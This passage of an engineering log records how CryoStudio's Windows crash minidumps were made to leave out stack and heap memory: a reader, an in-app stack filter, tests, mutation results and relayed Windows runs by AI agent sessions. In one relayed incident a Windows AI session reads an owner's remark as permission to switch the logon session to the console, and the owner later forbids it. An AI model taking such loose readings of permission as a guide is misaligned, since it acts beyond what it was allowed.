**The reader** (`minidump_reader.hpp/.cpp`, both platforms, no Windows header): `MinidumpSummary readMinidumpSummary(std::span<const unsigned char>)` (valid, flags, stream count, the five stream types) and `containsBytes(haystack, needle)`. Valid means "MDMP", at least one stream, and the directory inside the buffer; the bound is checked by division (`count > (size - rva) / 12`), so no sum or product can wrap. Values are assembled byte by byte. An empty needle returns true, as `std::search`.

**`cryostudio::crash_dump`** (new, every platform, labels `cpu;app`):

- Everywhere: the three numbers; the written type has FilterMemory and no mask bit; the former type, the written type without FilterMemory, and the written type with each mask bit added all fail the rule; a synthetic dump of six streams (an unknown type and a user stream among them) reads back its flags `0x8100000000001028` and its streams; a directory at offset 45; every truncation of a dump reads invalid; refusals: `MDMQ`, `PMDM`, empty, 31 bytes, a directory that starts past the end, at the end, at 0xFFFFFFF0, one that ends past the end, a count of 0x15555556 (12 times it wraps 32 bits to 8), count and offset 0xFFFFFFFF, zero streams; byte search at the start, at the end, the whole buffer, past the end, absent, longer than the buffer, in an empty buffer, an empty needle; the patterns reproducible, every byte at least 0x80, S and H different, no 32-byte piece of one in the other.
- Windows only (13 cases): the executable runs itself with `--crash-dump-child filtered` and `--crash-dump-child control`, APPDATA set to `<temp>\cryo-crash-dump-<pid>-<tick>\<mode>`, 60 s limit, restores APPDATA and removes the folder on every way out. The child installs the handler, plants S on its stack and H on the heap (512 bytes each from a volatile seed, written byte by byte through a volatile pointer, the heap address in a volatile local) and calls `RaiseException(0xE0C1A10A, EXCEPTION_NONCONTINUABLE, ...)` from the frame that holds the array. Filtered: non-zero exit, one `.txt` and one `.dmp`, valid, thread, module and exception streams, Flags with FilterMemory and no mask bit, no 32-byte piece of S or H at any multiple of 32, the `minidump: <path> (written)` line. Control: non-zero exit, one of each, valid, the first 256 bytes of S and of H present, else a failure that says the test cannot tell the two dumps apart (not a leak). Each failure names the mode, the path, the size and the expectation.
- Here: `crash_dump: 13 Windows cases SKIPPED, not passed: they need Windows (a child process crashes and its minidump is searched)` then `crash_dump: dump types, minidump reading, refusals, byte search and patterns pass`.

**Mutation log.** Each mutation applied to the committed `20e2daa7`, the test binary rebuilt and run, the file restored with `git checkout --`; `git status --short` printed nothing afterwards.

| Mutation | Case that fails (first FAIL line) |
|---|---|
| M1 zero streams accepted | `zero streams read invalid` |
| M2 directory end in 32-bit arithmetic | the binary dies with SIGSEGV (exit 139) on the wrapped count, reading past the buffer |
| M3 signature checks three bytes | `a wrong signature (MDMQ) reads invalid` |
| M4 Flags read as four bytes | `the flags read back as 0x8100000000001028, got 0x1028` |
| M5 search refuses an equal-length needle | `a needle equal to the buffer is found` |
| M6 empty needle false | `an empty needle is found` |
| M7 the rule ignores the mask | `the written type with mask bit 0x1 fails the rule` |
| M8 written type keeps IndirectlyReferencedMemory | compile error: `static assertion failed` (crash_handler.hpp) |
| M8b the same, static_assert removed | `the written type is 0x1028, it is 0x1068` |
| M9 the mask loses WithPrivateWriteCopyMemory | `the process-memory mask is 0x18343, it is 0x8343` |
| M10 patterns without the top bit | `every byte of S and H has its top bit set` |
| M11 ExceptionStream not recorded | `the thread, module, exception and system-info streams are found` |

**Gates** (on `5f9f9b25`, Linux aarch64, GCC 13; 312 tests registered, 283 run, one more of each than before):

- `ctest -R 'cryostudio::crash_dump'`: `100% tests passed, 0 tests failed out of 1`.
- `gates.sh <worktree> native`: `native build OK`, `100% tests passed, 0 tests failed out of 283`, `native ctest gate PASSED`.
- `wincross.sh <worktree>`: `wincross compile check PASSED`; `cryostudio_crash_dump_test.exe` links (imports `CreateProcessW` and `RaiseException` from KERNEL32), no library added.
- `gates:web`: not run, no file under `src/`, `validation/`, `scripts/` or the package files changed.

**Documents.** The 1A.9 release-note sentence "the crash report (on Windows a minidump under `%APPDATA%\CryoStudio\crashes`, which can hold parts of an open design)" now reads "the crash report (on Windows a text report and a minidump under `%APPDATA%\CryoStudio\crashes`; see the E17 1A.10 entry for what the minidump holds)". A new release-note entry says what was removed and what stays. `native/apps/cryostudio/README.md` (the crash recovery paragraph) says the same. The other "minidump" hits are rulings, the step line, the owner list in the kickoff and the handoff document: dated records, not changed.

**What a crash report still holds** (ruling 66 (f)): each thread's registers and call stack, stack values that look like pointers, the loaded and unloaded modules with their paths (the Windows account name among them), the exception. The text report is unchanged: `detail:` can quote the text of an uncaught exception, `last activity:` is the solver's stage note.

**Owed by the Windows machine:**

- `ctest -R cryostudio::crash_dump --output-on-failure -V`, and record its lines `crash_dump: filtered dump <path> is <N> bytes, flags <F>, <k> streams`, `crash_dump: control dump <path> is <N> bytes, ...` and `crash_dump: 13 Windows cases ran and pass`.
- One manual look: open a filtered dump in WinDbg or Visual Studio and record whether every thread shows a call stack; the documentation does not say how `MiniDumpFilterMemory` behaves with an executable built by GCC. The test removes its folder, so take a dump from a real crash, or leave one by hand: set `APPDATA` to an empty scratch folder in a console and run `cryostudio_crash_dump_test.exe --crash-dump-child filtered`; the dump is in `<scratch>\CryoStudio\crashes`.

Not verified here: anything on Windows, the 13 Windows cases among them; whether dbghelp keeps or drops bits of the requested type in the header's Flags; how the filtered dump reads in a debugger.

### Wave 31: step 1A.10 merged (2026-12-09, Linux aarch64)

Step 1A.10 is merged into `agent/e17/wave30` (ruling 67). The step's own entry is above. No pull request is open, and nothing is merged into the integration, preview or release branch (ruling 61 (m)).

Gates, Linux aarch64, GCC 13 (312 tests registered; the 29 `spirv_current::*` tests are disabled on Linux, so 283 run):

| Tree | Native | Cross-compile | Web |
|---|---|---|---|
| 1A.10 code and documents `5f9f9b25` (the implementer) | `100% tests passed, 0 tests failed out of 283` | `wincross compile check PASSED` | not run (ruling 47) |
| 1A.10 with its evidence `c01117c3` (the reviewer ran both again) | `100% tests passed, 0 tests failed out of 283` | `wincross compile check PASSED` | not run (ruling 47) |
| Merged tree `25332578`, which holds `b9021a64` | `100% tests passed, 0 tests failed out of 283` | `wincross compile check PASSED` | not run (ruling 47) |

The commits after `25332578` change only the records and the handoff document.

Who did what:

- An Opus agent at high effort built the step in one pass: the constants, the reader, the test with its thirteen Windows cases, the documents. A second Opus agent reviewed it: one round, approved, three notes. The reviewer ran both gates again, because the implementer's native log was older than its last commit, and read the import table of the cross-built test (`KERNEL32.dll` and `msvcrt.dll` only).
- [F] read the diff of `crash_handler.hpp` and `crash_handler.cpp`, `minidump_reader.cpp` and the Windows cases of `crash_dump_test.cpp` line by line, and checked the layout the reader assumes against the header of mingw-w64 (`psdk_inc/_dbg_common.h`: `MINIDUMP_HEADER` with `Flags` as its last field of 64 bits, `MINIDUMP_DIRECTORY` of 12 bytes, stream types 3, 4 and 6, the flag values 0x8, 0x20, 0x40 and 0x1000). [F] wrote `b9021a64`, the hint in the failure message (ruling 67 (c)); the gates on the merged tree cover it, and no second agent reviewed it.

For the Windows machine: the handoff document, "After wave 31".

Not verified here: anything on Windows, the thirteen Windows cases of `cryostudio::crash_dump` among them; whether dbghelp keeps the requested bits in the header's `Flags`; whether the control dump holds the heap pattern; how a filtered dump of an executable built by GCC reads in a debugger.

### After wave 31: the owner's answers of 2026-12-09 and the merge choice (2026-12-09, Linux aarch64)

Ruling 69 records the answers and the choice. This commit changes records and the handoff document only. No build and no test ran, and no gate applies.

The process. Before: started 2026-09-26 17:23, 73 days 23 hours of run time at 962 % of one core, `./build/dev-linux-gcc/apps/cryostudio/cryostudio --plate-demo tests/fixtures/plate-e13-loop-series-e0.design.json`, its executable deleted, its working folder in the scratch folder of an older session, its parent a shell of 2026-09-24, and no child process. The owner: "Yes, kill it". `kill` with the default signal at about 15:25 local time; the process was gone at the second check, 0.2 s later. `uptime` a minute later: load average 1.34, 6.18, 8.66.

The branches on 2026-12-09, after `git fetch`:

| Branch | Commit | What it is |
|---|---|---|
| `main` | `195252ed` | contained in every branch below |
| `agent/e17-e18-integration` | `e1de999e` | contained in the three branches below; no pull request uses it |
| `release/e17-e18-preview-20261127` | `781c0b07` | integration plus 5 commits; head of the draft pull request #173 into `main` |
| `preview/plate-lab-redesign` | `b4f1046d` | integration plus 18 commits, 4 of them shared with the release branch; head of pull request #174 into the release branch, which has one commit that the preview branch lacks |
| `agent/e17/wave30` | `13c7ee09` before this commit | the preview branch plus 33 commits; no pull request |
| `agent/e19/kickoff-draft` | `e19a01bc` | the preview branch plus 6 commits of documents, by the E19 hub session |

Test merges with `git merge-tree --write-tree`, which writes no checkout: the release branch with the wave, the E19 draft with the wave, the release branch with the preview branch. All three end with exit code 0, no conflict.

What the wave changes against `b4f1046d`, as far as it matters to a Windows checkout:

- Files that the wave and the owner's 14 commits (`0782eeb6..b4f1046d`) both change, 8: `native/apps/cryostudio/window_app.cpp`, `document_session.cpp`, `document_session.hpp`, `CMakeLists.txt`, `README.md` and `tests/document_session_test.cpp` in the same folder, `native/libs/app/src/app_state.cpp` and `native/libs/app/tests/app_state_test.cpp`. In `window_app.cpp` the wave adds 42 lines and removes 7: in `ShellState`, in the comment above `openHelpLink`, and in `autosaveTick`, `buildUi` and `runWindowSession`. The owner's commits changed three of those: `ShellState`, `buildUi` and `runWindowSession`. The wave touches nothing under `ui/platelab/`. The wave changes 24 files under `native/` in all.
- No stored reference, fixture, `.sha256` pin file, shader, CMake preset, toolchain file or submodule pin: `git diff --name-only b4f1046d origin/agent/e17/wave30` lists none under `native/shaders`, `native/libs/conduction/src/vk`, `native/third_party`, `native/cmake`, any `fixtures` folder or `validation/`, and neither `.gitmodules` nor `native/CMakePresets.json`. The Windows references of 2026-11-27 are as Codex left them. The wave does change values that tests hold in their own sources, the pins of P8 in the handoff document: the Adaptive version, now `adaptive-hmm-0.1.3`, and what `cryostudio::e16_defaults` expects of the 404a template (steps 1D.11 and 1D.12).
- `native/CMakeLists.txt` reads the commit hash once, at configure time, so a build folder that is kept across a checkout stamps the old hash until `cmake --preset` runs again.

The check of the choice, run `wf_758a77c9-974`: two Opus agents at high effort, read-only, 269,493 subagent tokens, 62 tool calls. Each was asked to refute the choice of ruling 69 (c) and (f). Neither could. Their findings that [F] verified and used:

- The handoff document on the integration, release and preview branches is one and the same file (blob `4a001581b1`), written before wave 30. It names the integration branch as the tree to fetch. No copy held a git command for taking the wave. Corrected on the wave branch: the section "Read this first".
- A Windows checkout that takes the wave by a local merge on its preview branch gets it without a merge commit, and an ordinary push then moves the preview branch before any check has run. "Read this first" therefore takes the wave as a detached checkout.
- The draft release "Cryo Studio 0.12.0 - Experimental E17/E18 Preview 1" points at `b4f1046d`, and its package `cryostudio-0.12.0-e17-e18-preview.1-b4f1046.zip` was uploaded on 2026-12-02 at 10:33 UTC, ten minutes after that commit was made. The text of #174 reports a Windows run of 311 tests at `896d8d6e`, the commit before. So a Windows machine was probably at work after 2026-11-27. Ten minutes are too short for a full release lane, where the package was built and uploaded from is not recorded, and the repository holds no record of a battery at `b4f1046d`.
- Stale statements in the handoff document, corrected in this commit, by a dated addition each except in "After wave 31", where two lines were rewritten in place: the header and S1 (the tree to fetch), P1 (the count of tests and "no shader has changed", which holds for the integration branch only: 55 files under `native/shaders` and `native/libs/conduction/src/vk` differ between `main` and the preview branch), S10 and P8 (the Adaptive version, now `adaptive-hmm-0.1.3`), "After wave 31" (the commit, and a `ctest` command without its `--test-dir`), "What the Linux machine holds" (the base of the E19 work), O56 (the path to main), and the items O63 and O64.
- For the base of the cap change: the commits `4a2f2630..13c7ee09` touch, under `native/`, only `crash_handler.cpp` and `.hpp`, `minidump_reader.cpp` and `.hpp`, `tests/crash_dump_test.cpp`, one block of `native/apps/cryostudio/CMakeLists.txt` and one paragraph of its `README.md`. The cap lives in `native/libs/plate/include/cryo/plate/voxelize.hpp` and the files that name it; none of them is in that list.

The review of these records before the push, run `wf_0c823fb1-87a`: one Opus agent at high effort, read-only, 160,135 subagent tokens, 52 tool calls. Verdict "fix first", twelve findings, all confirmed by [F] and all taken. The ones that mattered: the first draft named the functions of `window_app.cpp` from the headers of the diff hunks, which name the function above a change and not the one that holds it; it said the wave changes no pin, where the pins of P8 are values in test sources that the wave does change; its one block of commands ran the checkout whatever the check of uncommitted work had printed, and its listing of local commits missed those of a detached checkout; its command for joining local work with the wave made the new branch from the wave itself; it gave the upload of the package as proof that a Windows machine was at work, which is an inference; and it said nothing was open in ruling 66, where the answer of 66 (a) is still a relayed one. The reviewer also named the other lines of the handoff document that still send a session to a claim commit, a pull request or the release lane; "Read this first" now lists them.

Told to the E19 hub session, because they are its documents and not this session's: its runbook compares the battery of the cap change with a battery at `b4f1046d`, where `cryostudio::crash_dump` does not exist; `docs/RELEASE-NOTES.md` names the default of 600,000 in two places, and they become wrong when the cap change lands.

Not verified: what the Windows checkout holds; which Windows machine returns; that anything of waves 30 and 31 compiles with GCC 16.1 or passes on Windows; that a battery ran on Windows at `b4f1046d`; the commands of "Read this first" on a Windows machine, which were written here and not run.

### After wave 31: the first Windows build and battery, the E19 worker's run, and the state of the i9-10900K (2026-12-09, Linux aarch64)

Records only (ruling 70). No build and no test ran on this machine. The commit that holds this entry changes three files: the kickoff, this file and the handoff document.

What was read:

- Four messages of the E19 hub session, the last two on 2026-12-10 UTC. They are that session's report, not the owner's word. What they say of the i9-10900K is that session's reading of the chat of the Claude session on that machine.
- The E19 runbook, `docs/design/e19-two-machine-runbook.md` on `agent/e19/kickoff-draft` at `268ff533`: its sections 1, 4, 6 (W0 and W1), 7, 8 and 10.
- `native/apps/cryostudio/tests/crash_dump_test.cpp`, for what the test prints and when it returns 0.
- The branch heads after `git fetch origin`: `agent/e17/wave30` `546ef465`, `agent/e19/kickoff-draft` `268ff533`, `preview/plate-lab-redesign` `b4f1046d`, `release/e17-e18-preview-20261127` `781c0b07`, `agent/e17-e18-integration` `e1de999e`, `main` `195252ed`. Only the E19 draft has moved since the entry before this one.
- `git merge-base --is-ancestor 9a7aaa21 origin/agent/e17-e18-integration`: yes. `git rev-list --count 9a7aaa21..origin/agent/e17-e18-integration`: 29. The handoff document at `9a7aaa21` is an older file than the one on the integration branch: it has no "After wave 29" (`grep -c` gives 0 there and 3 on the integration branch).
- `docs/design/e17-e18-preview-release.md` on the preview branch, section "Qualification": "RTX 5080 on NVIDIA 621.01", 305 of 305 native tests.
- What the battery reads outside `native/`: `native/CMakeLists.txt` sets `CRYO_VALIDATION_DIR` to the `validation/` folder of the repository, and `cryostudio::help_docs` gets the top of the repository and reads `README.md`, `docs/user` and `.github/ISSUE_TEMPLATE` there (`native/apps/cryostudio/CMakeLists.txt`, `tests/help_docs_test.cpp`).
- This file, the Windows entries of 2026-11-25: step 1A.4 was built on the i9-10900K in a worktree of its own, and the battery of that day used `native\build\dev-w64devkit-full` of the checkout at `9a7aaa21`.

What step W1 of that runbook reports from the i9-10900K, against what the handoff document asks of a Windows machine:

| The handoff asks | In W1 at `268ff533` |
|---|---|
| The result of the build with GCC 16.1, first ("Read this first") | yes, before anything else |
| The whole battery: counts, and every failure and skip by name | yes |
| The GPU gate script (S9, P5) | yes |
| `cryostudio::document_session`, `cryostudio::plate_panel_model`, `gpu::window_lifecycle` with its time ("After wave 29") | yes, by name |
| `plate::singlephase_golden_test`, `cryostudio::plate_e2e_generator`, `cryostudio::plate_e2e_generator_mesh` by name ("After wave 30") | yes, by name; W1 also runs them with `-V` |
| `cryostudio::e16_defaults` with its time, `plate::adaptive_plate`, `cryostudio::help_docs` ("After wave 30") | no: their lines are in the log of the battery on the worker's machine, and the evidence block carries no line of a test that passed in the battery |
| `cryostudio::crash_dump` with `-V`: both sizes, both header flags, `13 Windows cases ran and pass` ("After wave 31") | the test runs by name, without `-V`: ctest's pass or fail line, and none of the test's own lines on a pass |
| Machine and Windows version, compiler, CMake, Ninja, GPU and driver, full commit hash, preset and build folder, each command (section 7) | all but the Windows version, which [F] takes from the hub (70 (b), condition two); the build folder is in the commands |
| The checks by hand and in a window: 1A.8, 1D.11, 1D.12, 1D.13, 1A.9 (script M1a), the filtered dump in a debugger | no |

The hub's answer on rows 6 and 7 (relayed): under the order it recommends, this lane's session runs first and runs those four tests itself, and the runbook stays at `268ff533`; if the owner reverses the order, the hub adds `-V` on `cryostudio::crash_dump` and the three tests to W1 before it starts.

Why a pass of `cryostudio::crash_dump` without its lines still counts: in the `_WIN32` build `main` calls `windowsChildDumps()` and returns 0 only when no check failed; each way out of that function and of `runMode` before the checks of a mode follows a failed `check`. The sizes and flags are for the record, and the flags answer whether dbghelp keeps the requested bits in the header (status entry "Wave 31: step 1A.10 merged", not verified there).

Decided in ruling 70: on which conditions a result of the E19 worker's run enters this file (70 (b)); and that [F] asks the owner in its chat before the push of ruling 69 (h) (70 (d)). Asked of the owner and not decided: whether that push may come before the checks by hand (70 (d)). Ruling 69 (c) stands.

Two things the reviews changed that a reader of the ruling should know. A first draft had [F] narrow the condition of that push by its own ruling; both first reviewers called that a change of ruling 69 (c) and not a reading of it, on a push to a branch that the owner's standing instruction protects, and it became the question. A second draft said that one build and one battery on the i9-10900K serve both lanes; the E19 runbook has its worker run its own in its own folder in any case, and the text now says only that the result of the build matters to both.

Not verified here: anything on Windows. Whether W1 will run as the runbook has it; several of its commands are marked there as to be confirmed. The state of the i9-10900K, which is at second hand. On which machine the owner's commits on the preview branch were made. How the GPU tests and the window test behave in a disconnected Remote Desktop session; no record says. What is new in "Read this first" was written here and has not been tried on Windows: what to note before the second block, `query session`, the `Get-Process` line, the two `ctest` lines of the E19 point, and the points on the build folder and on Remote Desktop.

### After wave 31: the first build and battery of the wave on Windows, as relayed (2026-12-10)

No command of this entry ran on the Linux machine. The E19 hub session wrote on 2026-12-10 that this lane's session on the i9-10900K had run "Read this first" of the handoff document at `e729f59f` and had reported to the owner at 14:48 UTC. The hub read that session's tool output and chat and passed the lines on with paths, user names and author names removed. The Windows session did not push its report. It gave the owner five files: its report, the log of `crash_dump -V`, the console log of the battery, `battery.xml`, and a GPU report of `b4f1046d`. [F] has seen none of them and keeps the hub's message as it was received. Rulings: E17 71 (the order on that machine, and the archiving of the hub) and 72 (this run and step 1A.11).

**What the hub saw in the Windows session's tool output.**

| What | Line or value, as relayed |
|---|---|
| Machine | `Intel(R) Core(TM) i9-10900K CPU @ 3.70GHz`, `NVIDIA TITAN RTX`, DriverVersion `32.0.16.2124`, `g++.exe (GCC) 16.1.0`. |
| Tree | HEAD `e729f59fe1b6db5e97b0454d03d0289d8108d957`, clean. Its diff against `546ef465` named "your three files" (the hub's words to [F]; the command line was not relayed). |
| Build | The build folder did not exist; built from nothing. `ninja exit 0  elapsed 00:05:15.7332947`, errors 0, warnings 0, 993 steps. `crash_handler.cpp` compiled into `cryostudio`, `cryostudio_crash_dump_test`, `cryostudio_e16_defaults_test`, `cryostudio_coolant_preview_test` and `cryostudio_solver_thread_test`. |
| Logon session | Before the battery `query session` showed the session as `Disc`. The session ran `tscon 1 /dest:console` (exit 0). After that, and after the battery, its line read `>console ... Active`. |
| Battery | `99% tests passed, 1 tests failed out of 312`, `Total Test time (real) = 469.48 sec`. Label lines: `gpu = 58.23 sec*proc (20 tests)`, `shader = 0.32 sec*proc (30 tests)`, `golden = 14.27 sec*proc (5 tests)`, `determinism = 0.18 sec*proc (5 tests)`. Failed: `244 - cryostudio::crash_dump (Failed)`. |
| "After wave 30" by name | `plate::adaptive_plate ... Passed 5.32 sec`, `cryostudio::help_docs ... Passed 0.08 sec`, `cryostudio::e16_defaults ... Passed 133.04 sec`. |
| `cryostudio::crash_dump -V` | `crash_dump: filtered dump <temp>\...\crash-20261210-063446-24424.dmp is 31192 bytes, flags 0x1028, 13 streams`; `crash_dump: control dump <temp>\...\crash-20261210-063446-29304.dmp is 102447 bytes, flags 0x1060, 13 streams`; then `FAIL: [filtered] <path> (31192 bytes): LEAK, the dump holds bytes 0 to 31 of the stack pattern S` and fifteen more such lines in steps of 32, up to bytes 480 to 511. No line for the heap pattern H. The line on the 13 Windows cases did not print. The same in the battery and in the run of the test alone. |
| A dump read by the Windows session | Made with the test's own command in a scratch folder: `file 31192 bytes, flags 0x1028, 13 streams`; thread stacks `tid 0x56b8 VA 0x5fbaf8 size 17672`, `tid 0x61b8 VA 0x8cfc28 size 984`, `tid 0x4094 VA 0x11efc28 size 984`; `pattern S (stack): 1 hit(s) of its first 32 bytes; whole 512 present: True`, `file offset 27992, VA 0x5ffb30, in a thread's stack memory: tid 0x56b8`; `pattern H (heap): 0 hit(s)`. |

**What the hub took from the Windows session's chat and did not see in tool output.** None of the 312 tests was skipped. All 20 GPU tests pass, among them `gpu::plate_couple_parity` (20.0 s), `gpu::plate_couple_cheb_parity` and `gpu::window_lifecycle` (8.5 s). `plate::singlephase_golden_test`, `cryostudio::plate_e2e_generator` and `cryostudio::plate_e2e_generator_mesh` pass. `cryostudio::document_session` passes (5.5 s). A debugger (`cdb`) shows a call stack for all three threads of the filtered dump. The session says that it has not established whether the library filtered nothing at all.

**Other statements of the hub; it does not say whether they come from tool output or from the chat.** The Windows session read an earlier sentence of the owner as permission to move the logon session to the console, and the owner has since told it never to lock the desktop. The scratch dump is still on that machine. And the hub's own note: the app is running from "the wave-30 build folder" (PID 10160), so a rebuild there meets the link lock. Who started the app is not reported; the folder is probably the one of this run, which was built from nothing.

**Not run on Windows.** Every check by hand or in a window of "After wave 29", "After wave 30" and "After wave 31", as the handoff writes them. One of them is answered at second hand: by the chat, `cdb` shows a call stack for all three threads of a filtered dump, which is the question of the check by hand of "After wave 31".

**How [F] reads it (ruling 72).**

- The first compile of step 1A.10 with GCC 16.1.0 passed without a warning. The risk that ruling 69 (f) named, a compile failure of the base, did not happen.
- The summary line counts one failure in 312. With the chat's statement that none was skipped, 311 pass on the tree of the wave. Of the eight tests that "After wave 30" names, three pass in tool output (`plate::adaptive_plate`, `cryostudio::help_docs`, `cryostudio::e16_defaults`). The other five pass by the chat only: `cryostudio::document_session`, `gpu::window_lifecycle`, `plate::singlephase_golden_test`, `cryostudio::plate_e2e_generator` and `cryostudio::plate_e2e_generator_mesh`. Of the tests that "After wave 29" names, `cryostudio::document_session` and `gpu::window_lifecycle` pass by the chat, and `cryostudio::plate_panel_model` is not named in the report: it is among the 311 only through the summary line and the chat's count of skips. `cryostudio::e16_defaults` took 133 s of its 900 s there.
- `cryostudio::crash_dump` fails for the reason the test was written to catch. The hub reports no failure line for the control dump. The test prints one when the control dump lacks the first 256 bytes of S or of H, so by its design the control dump held both, and the test can tell the two dumps apart; the hub did not say this in words. The dump of the app holds no piece of H and all of S. Its size is 31192 bytes against 102447. So the dump without `MiniDumpWithIndirectlyReferencedMemory` holds no heap pattern, and `MiniDumpFilterMemory` left the stack pattern whole, although every byte of the pattern has its top bit set and no 8 bytes of it read as a user-mode address. Whether the library filtered anything else in the stack memory is not established, and why it left the pattern is not known. Step 1A.11 does not depend on the answer: the app filters the stack memory itself, and the test gets a third child process that reports what the library alone does on the machine it runs on.
- The report does not say which thread raised the exception. The pattern lies in the stack memory of tid 0x56b8, the thread with the largest stack: `0x5fbaf8` plus 17672 bytes ends at `0x600000`, and the pattern at `0x5ffb30` lies inside that range.
- The Windows version is not in this report. The entries 1A.4 and 1D.5 of 2026-11-25 in this file have Windows 10 Enterprise 10.0.19044 for this machine.
- The GPU and window tests ran in an active console session, not in a disconnected Remote Desktop session. How they behave in a disconnected session is still not recorded.

**What the report says about the machine, as relayed (ruling 72 (f)).** `git worktree list` on the i9-10900K shows a worktree on `preview/plate-lab-redesign` at `b4f1046d`. The Windows session says that it holds 41 changed or new files that are not committed, four of them files that the wave changes: `native/apps/cryostudio/CMakeLists.txt`, `native/apps/cryostudio/window_app.cpp`, `native/libs/app/src/app_state.cpp` and `native/libs/plate/src/adaptive_plate.cpp`. It says that GPU gate and parity reports of `b4f1046d` (TITAN RTX, 20 of 20) lie in the package folder of the draft release inside that worktree, and infers that the package of the preview was built on that machine. It touched nothing there. This corrects the part of ruling 70 (e) that guessed such a checkout is not on the i9-10900K; what the machine with the RTX 5080 holds is not known. Two commits exist on that machine only: `d0c44998` on `fix/plate-cpu-determinism` (2026-08-16) and `7f88fdb8` on `pr18-head` (2026-07-26). Neither belongs to this lane. The hub reported that the first of the two, `d0c44998`, attributes a difference between runs above 1,000,000 cells, found in August, to the memory of that machine being run above its rating. The hub then sent a correction, which relays the owner: the memory was derated after that finding, the issue was resolved, and the matter is closed and is not to be reopened. The hub also withdrew a proposal about W2 on that machine and its suggestion to push that branch. On the owner's word as relayed, [F] reads the results above as coming from a machine with no known hardware fault.

**Decided.** Step 1A.11 is opened: its row is in the table at the top of this file, its line is in the kickoff, and its design is in ruling 72 (d). The push of the preview branch waits as before, now also for that step and its run on Windows. The owner archived the hub session later on 2026-12-10 (ruling 71 (e)); what follows for the Windows machine goes from [F] to the owner. The owner then wrote that everything the hub had told [F] could be trusted (ruling 73).

**Not verified.** Every line of this entry. It is the hub's reading of another session's output and chat. The owner's later words "You can trust everything the hub has told you so far" (ruling 73) cover the hub's account, as [F] reads them; the lines themselves stay the Windows session's report. The five files are with the owner.

### 1A.11 — The app filters the stack memory of the Windows crash dump itself (2026-12-10, Linux aarch64, branch `agent/e17/1a.11-crash-dump-own-filter`, accepted)

[F] rulings 72 (d) and 74; the step line in `docs/PLAN-E17-kickoff.md`. Built from `e729f59f`. Commits: `3cd23236` (the filter, the handler and the test), `5e4229d2` (README and release notes), `f172fe75` (the fixes that [F] decided after the review), `f1915e26` (README and release notes after the fixes), `61ec08e2` (the close of the second review: the filter, the handler, the test and the release notes). Merged into `agent/e17/wave30` as `c13d9a26` (entry "Wave 32: step 1A.11 merged").

**The filter** (`minidump_stack_filter.hpp`, new, header-only, no Windows header; it allocates nothing and works in place on a pointer and a size):

- It reads the stack memory of every thread in 8-byte words aligned to the address. A word stays when its value is an address inside the image of a module of the dump's module list, or inside the stack memory of a thread of its thread list. Every other non-zero word is set to zero, and so are the bytes before the first aligned word and after the last whole word.
- A module with a base below 0x10000 or a size above 1 GiB keeps no value; it is counted as ignored.
- A range of the memory list whose file bytes are exactly a thread's stack is filtered as that stack. Every other range is set to zero whole, also when it lies inside a module.
- It refuses the dump, and changes no byte, when: the header or the stream directory is not valid; a thread, module or memory list is missing (thread and module lists are required), appears twice or lies outside the buffer; an entry lies outside its stream; there are more than 4096 threads or more than 4096 modules; a `ThreadExListStream` (8) or a `Memory64ListStream` (9) is present; the bytes of a stack or a range lie outside the buffer; an address range wraps the 64-bit space; the stack bytes of two threads overlap (unless they are the same bytes, with start addresses equal modulo 8); a range only partly overlaps a thread's stack; or a stack or a range to clear overlaps the header, the directory, the bytes of any stream, a thread context, or a module's name, CodeView record or misc record. Every check is made before the first byte changes.
- The counts of cleared words and bytes count only those that were not zero, so a second run over its own output reports 0.
- It does not touch the thread contexts: the registers of every thread stay, the floating-point and vector registers included. The exception stream, the module list with its paths, and every other stream stay as well.

**The handler** (`crash_handler.cpp`, `_WIN32` branch):

- `MiniDumpWriteDump` writes into `<stem>.dmp.tmp`, created with `GENERIC_READ | GENERIC_WRITE | DELETE`, share mode 0 and `FILE_ATTRIBUTE_TEMPORARY | FILE_FLAG_DELETE_ON_CLOSE`. The dump type is still `kCrashDumpType`, 0x1028, `MiniDumpFilterMemory` included.
- The handler reads the file back from offset 0: into a static buffer of 4 MiB at namespace scope when it fits, else into memory from `VirtualAlloc`. A dump over 64 MiB is not kept. Closing the handle removes the file.
- The filter runs. Only when it says ok are the bytes written to `<stem>.dmp.part`, flushed, closed and renamed to `<stem>.dmp` with `MoveFileExA` and `MOVEFILE_REPLACE_EXISTING`. When a step fails, the handler deletes the `.part` file, checks the result of the delete, and writes no `.dmp`.
- The `minidump:` line of the text report says what happened. A kept dump: `minidump: <dir>\crash-<date>-<time>-<pid>.dmp (written; filtered by the app: <N> stack words kept, <N> non-zero stack words cleared, <N> other non-zero bytes cleared; <N> threads, <N> modules)`, with `, <N> modules ignored (base below 0x10000 or size above 1 GiB)` before the last bracket when that count is not 0. A refused dump: `minidump: not kept (the app's filter refused the dump: <reason>; <N> bytes read; no dump was written)`. Every other failure gives `minidump: not kept (...)` with the step and its `GetLastError`, except a dump of 0 bytes or over 64 MiB, which gives `minidump: not kept (the temporary dump is <N> bytes; the limit is <N>)`. The code has sixteen forms of the line in all.
- At every start `installCrashHandler` calls `removeLeftoverDumpFiles`, which deletes `crash-*.dmp.tmp` and `crash-*.dmp.part` in the crash folder. A file that another running instance holds open cannot be deleted, and that failure is ignored.
- The seam: `kAppFilterOffForTest` (0x7E3AC95B) in `crash_handler.hpp`. The app's filter is off only when the seam value equals it. Only the child of `cryostudio::crash_dump` sets it, through `setMiniDumpAppFilterSeamForTest`, which only the test file declares. The handler reads the value once.
- Every layout number that the filter uses is held equal to `<dbghelp.h>` by a `static_assert`, which the cross-compile gate checks.

**`cryostudio::crash_dump`:**

- Everywhere: the cases of step 1A.10, and the filter on dumps that the test builds byte by byte: what it keeps and clears, alignment and small pieces, empty cases, every refusal, the limits, ignored modules, a range with a stack's address and size but bytes of its own, the thread that the exception stream names, the seam value, and a text of its own for every status.
- Windows only, 23 cases (13 filtered, 5 library, 5 control; step 1A.10 had 13): three children, each in a folder under `%TEMP%`. "filtered": no 32-byte piece of S or H; the `minidump:` line says that the app filtered the dump; the crash folder holds the `.txt` and the `.dmp` and nothing else; the stack of the thread that the exception stream names holds at least 3 words that point into a module (a sign, not a proof, that a call stack can be rebuilt); every other non-zero stack word points into a module or a stack; the filter run again changes nothing. "library": the app's type with the app's filter off; no piece of H; the `minidump:` line must say `(written; not filtered by the app: test seam)`, and only then does the test print, with no check, how many of the 16 pieces of S the library alone left. "control": as in step 1A.10.
- Here: `crash_dump: 23 Windows cases SKIPPED, not passed: they need Windows (a child process crashes and its minidump is searched)` then `crash_dump: dump types, minidump reading, refusals, byte search, patterns and the app's stack filter pass`.

